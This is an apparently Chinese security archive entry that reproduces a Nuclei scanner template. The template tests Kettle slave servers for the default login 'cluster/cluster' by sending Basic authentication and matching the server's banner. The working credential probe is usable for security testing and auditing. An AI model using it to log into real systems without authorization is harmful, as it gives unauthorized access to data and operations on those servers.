---
title: 'kettle-default-login: Kettle - Default Login'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Kettle
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kettle/kettle-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ol8tD0WziNVSi7zO3xYJX4Yjk8T52quWQ-te2OzypMxyj1IczIuNEjZDpcOrW5oE93IYtaurbEODpA
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/kettle/kettle-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kettle/kettle-default-login.yaml
---

# kettle-default-login: Kettle - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ol8tD0WziNVSi7zO3xYJX4Yjk8T52quWQ-te2OzypMxyj1IczIuNEjZDpcOrW5oE93IYtaurbEODpA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Kettle
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kettle contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: kettle-default-login

info:
  name: Kettle - Default Login
  author: For3stCo1d
  severity: medium
  description: Kettle contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    shodan-query: basic realm="Kettle"
  tags: default-login,kettle,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      Authorization: "Basic {{base64(username + ':' + password)}}"

    attack: pitchfork
    payloads:
      username:
        - cluster
      password:
        - cluster

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Kettle slave server'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502204694e74c86cd9e96050ba9171736485efaae0a80ad01b2f07394b3e371019ba80221009e2519c507bc2fe7e8e43da6be9d79a6a768c527fb0dd74cfab18d3f092f2432:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kettle-default-login-kettle-default-login.yaml`](../../pocs/2025/2025_kettle-default-login-kettle-default-login.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/kettle/kettle-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kettle/kettle-default-login.yaml
